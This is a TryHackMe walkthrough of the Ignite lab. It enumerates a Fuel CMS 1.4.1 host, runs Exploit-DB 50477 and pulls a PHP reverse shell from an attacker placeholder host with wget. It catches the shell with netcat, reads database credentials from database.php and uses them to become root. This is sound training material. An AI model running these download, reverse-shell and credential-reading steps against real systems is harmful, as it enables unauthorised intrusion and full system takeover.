# Ignite — TryHackMe Walkthrough

A walkthrough of the **Ignite** room on TryHackMe, covering network reconnaissance, web directory enumeration, discovery of an exposed Fuel CMS 1.4.1 installation, and remote code execution using the public exploit referenced in the report (Exploit-DB 50477). The walkthrough then establishes an interactive shell as `www-data`, retrieves the user flag, performs local enumeration with LinPEAS, discovers database credentials in Fuel CMS configuration, and uses the recovered credentials to switch to the root account.

> **Disclaimer:** This write-up is for the intentionally vulnerable TryHackMe lab only. Perform testing only against systems you own or have explicit permission to assess. Target addresses, credentials, callback addresses, exploit files, and flags are lab-specific and must not be reused elsewhere.

## Machine Information

| Property | Details |
|---|---|
| Platform | TryHackMe |
| Machine | Ignite |
| Difficulty | Easy |
| Operating System | Linux — Ubuntu (Apache service fingerprint) |
| Machine Type | Boot2Root |
| Primary Services | HTTP (80) |
| Web Application | Fuel CMS 1.4.1 |
| Main Vulnerabilities | Fuel CMS 1.4.1 remote code execution; exposed database credentials and password reuse |
| Initial Access | Fuel CMS RCE → reverse shell |
| User Context | `www-data` |
| Privilege Escalation | Recover database/root password from `database.php`, then `su root` |
| Final Access | Root |

## Scope

The assessment focuses on the exposed HTTP service and the Fuel CMS application. The documented attack path includes web content discovery, CMS identification, exploitation of the vulnerable Fuel CMS version, reverse-shell access, local file enumeration, credential discovery in the application configuration, and root account access using the recovered password.

## Objectives

- Enumerate the target's exposed services.
- Discover web paths and inspect `robots.txt`.
- Identify the Fuel CMS login page and version.
- Test the default credentials shown in the lab report.
- Execute the public Fuel CMS RCE proof of concept.
- Transfer and trigger a PHP reverse shell.
- Retrieve the user flag as `www-data`.
- Run LinPEAS and inspect the discovered application configuration.
- Recover the database credentials from `database.php`.
- Test the recovered password for root account access.
- Retrieve the root flag.

## Skills & Tools

`Nmap` · `Gobuster` · `Fuel CMS` · `Exploit-DB` · `Python` · `PHP` · `Netcat` · `wget` · `LinPEAS` · `Linux Enumeration` · `su`

## Attack Path

```text
Network reconnaissance
        |
        v
Web directory enumeration
        |
        v
robots.txt reveals /fuel/
        |
        v
Fuel CMS 1.4.1 login
        |
        v
Default credentials (admin:admin)
        |
        v
Exploit-DB 50477 — remote code execution
        |
        v
Host a PHP reverse shell
        |
        v
Download and trigger reverse shell
        |
        v
Interactive shell as www-data
        |
        v
Retrieve user flag
        |
        v
LinPEAS local enumeration
        |
        v
Read Fuel CMS database.php
        |
        v
Recover root password
        |
        v
su root
        |
        v
Retrieve root flag
```

## Walkthrough

### 1. Network Reconnaissance

Start with an Nmap scan to identify open ports, running services, and the web server version. The report identifies HTTP on port `80`, served by Apache on Ubuntu. No other externally accessible service is shown in the scan.

**Nmap command:**

```bash
nmap -sC -sV -p- <TARGET_IP>
```

![Ignite walkthrough evidence 01](assets/ignite-stage-01.png)

### 2. Web Directory Enumeration

Enumerate the web server for hidden directories and files. The report uses Gobuster and discovers `robots.txt`, which contains a reference to the `/fuel/` directory.

**Gobuster command:**

```bash
gobuster dir -u http://<TARGET_IP>/ -w <WORDLIST_PATH>
```

![Ignite walkthrough evidence 02](assets/ignite-stage-02.png)

Review the discovered `robots.txt` file:

```bash
curl http://<TARGET_IP>/robots.txt
```

The `/fuel/` path leads to the Fuel CMS login page.

### 3. Fuel CMS Enumeration and Login

Browse to the discovered CMS path:

```text
http://<TARGET_IP>/fuel/
```

The report identifies the Fuel CMS login interface and tests the default credentials `admin:admin`, which successfully authenticate to the CMS dashboard in this lab.

![Ignite walkthrough evidence 03](assets/ignite-stage-03.png)

![Ignite walkthrough evidence 04](assets/ignite-stage-04.png)

The dashboard and application fingerprint identify the target as **Fuel CMS 1.4.1**. This version is associated with a known remote code execution vulnerability. The report uses the public Exploit-DB proof of concept numbered `50477`.

### 4. Exploit Fuel CMS Remote Code Execution

Download or prepare the proof of concept from Exploit-DB:

- [Exploit-DB 50477 — Fuel CMS 1.4.1 RCE](https://www.exploit-db.com/exploits/50477)

The report runs the script with Python 3 and supplies the target URL:

```bash
python3 50477.py -u http://<TARGET_IP>/
```

The exploit opens an interactive command prompt. Validate execution with a basic command:

```text
id
```

The report's output identifies the web application process as `www-data`.

![Ignite walkthrough evidence 05](assets/ignite-stage-05.png)

### 5. Prepare the PHP Reverse Shell

To obtain a more useful interactive shell, prepare a PHP reverse-shell script and configure its callback address and port. The callback IP must be the address of your own reachable TryHackMe VPN interface, not the target address.

**Reverse-shell settings:**

```text
ATTACKER_IP=<ATTACKER_IP>
ATTACKER_PORT=1234
```

The report shows the PHP reverse-shell file being edited with the callback details.

![Ignite walkthrough evidence 06](assets/ignite-stage-06.png)

### 6. Host and Transfer the Reverse Shell

Place the modified `php-reverse-shell.php` file in a directory on the attacking machine and start a temporary Python HTTP server:

```bash
python3 -m http.server 80
```

![Ignite walkthrough evidence 07](assets/ignite-stage-07.png)

From the Fuel CMS exploit's command prompt, use `wget` to download the PHP file to the target:

```bash
wget http://<ATTACKER_IP>/php-reverse-shell.php
```

Confirm that the file is present:

```bash
ls -la
```

![Ignite walkthrough evidence 08](assets/ignite-stage-08.png)

### 7. Start the Listener and Trigger the Reverse Shell

Start a Netcat listener on the same port configured in the PHP reverse-shell file:

```bash
nc -nvlp 1234
```

![Ignite walkthrough evidence 09](assets/ignite-stage-09.png)

Trigger the uploaded PHP file by requesting it through the target web server:

```text
http://<TARGET_IP>/php-reverse-shell.php
```

![Ignite walkthrough evidence 10](assets/ignite-stage-10.png)

When the PHP script executes, the listener should receive a connection. Verify the shell identity:

```bash
whoami
id
```

The report confirms an interactive shell as `www-data`.

![Ignite walkthrough evidence 11](assets/ignite-stage-11.png)

### 8. Retrieve the User Flag

Enumerate the filesystem and navigate to the `www-data` home directory. The report locates `flag.txt` under `/home/www-data/`.

```bash
cd /home/www-data
ls -la
cat flag.txt
```

![Ignite walkthrough evidence 12](assets/ignite-stage-12.png)

### 9. Local Enumeration with LinPEAS

Transfer `linpeas.sh` to the target using the same temporary HTTP server approach, then execute it to enumerate local privilege-escalation opportunities.

**On the attacking machine:**

```bash
python3 -m http.server 80
```

**From the target shell:**

```bash
wget http://<ATTACKER_IP>/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh
```

The report's LinPEAS output highlights Fuel CMS application files, including the database configuration file.

![Ignite walkthrough evidence 13](assets/ignite-stage-13.png)

### 10. Inspect Fuel CMS Database Configuration

LinPEAS points to the Fuel CMS database configuration file:

```text
/var/www/html/fuel/application/config/database.php
```

Read the file and inspect the database connection settings:

```bash
cat /var/www/html/fuel/application/config/database.php
```

![Ignite walkthrough evidence 14](assets/ignite-stage-14.png)

The report identifies the database username and password in the configuration. The screenshot shows the database username as `root` and a password value that is reused for the system root account in this lab. Treat configuration secrets as sensitive and do not reuse or publish them outside the authorized exercise.

![Ignite walkthrough evidence 15](assets/ignite-stage-15.png)

### 11. Switch to Root

Use the recovered password to switch to the root account:

```bash
su root
```

Enter the password recovered from the configuration file when prompted. Verify the account context:

```bash
whoami
id
```

The expected identity after successful authentication is `root`.

![Ignite walkthrough evidence 16](assets/ignite-stage-16.png)

### 12. Retrieve the Root Flag

Once root access is confirmed, navigate to the root home directory and read the flag:

```bash
cd /root
cat root.txt
```

![Ignite walkthrough evidence 17](assets/ignite-stage-17.png)

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| Fuel CMS 1.4.1 remote code execution | Critical | Allows unauthenticated or low-friction command execution through the vulnerable application path |
| Default CMS credentials (`admin:admin`) | High | Provides access to the CMS administration interface |
| Sensitive database credentials stored in application configuration | High | Exposes database access details to an attacker with filesystem read access |
| Password reuse between database and root accounts | Critical | Allows application credentials to be used to obtain operating-system root access |

## Remediation Recommendations

- Upgrade Fuel CMS to a supported version that is not affected by the reported RCE vulnerability.
- Remove default credentials and enforce strong, unique administrator passwords.
- Restrict access to CMS administration endpoints and monitor authentication attempts.
- Store secrets outside the web root and protect configuration files with strict ownership and permissions.
- Use separate credentials for the database and operating-system accounts; never reuse passwords across security boundaries.
- Apply least-privilege permissions to database accounts and avoid using the database root account for the application.
- Run the web application under a dedicated unprivileged service account.
- Review web-server file permissions and prevent the application account from reading unnecessary sensitive files.
- Rotate any credentials exposed during an assessment and review logs for unauthorized access.

## References

- [TryHackMe — Ignite](https://tryhackme.com/room/ignite)
- [Exploit-DB 50477 — Fuel CMS 1.4.1 RCE](https://www.exploit-db.com/exploits/50477)
- [Fuel CMS](https://www.getfuelcms.com/)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Gobuster](https://github.com/OJ/gobuster)
- [LinPEAS](https://github.com/peass-ng/PEASS-ng)

---

*All 17 screenshots are embedded directly in this README using standard Markdown image syntax. Images are stored in `assets/` and placed alongside the matching walkthrough stage from the original DOCX. Commands are provided as copyable code blocks; environment-specific IP addresses and paths use placeholders where appropriate.*
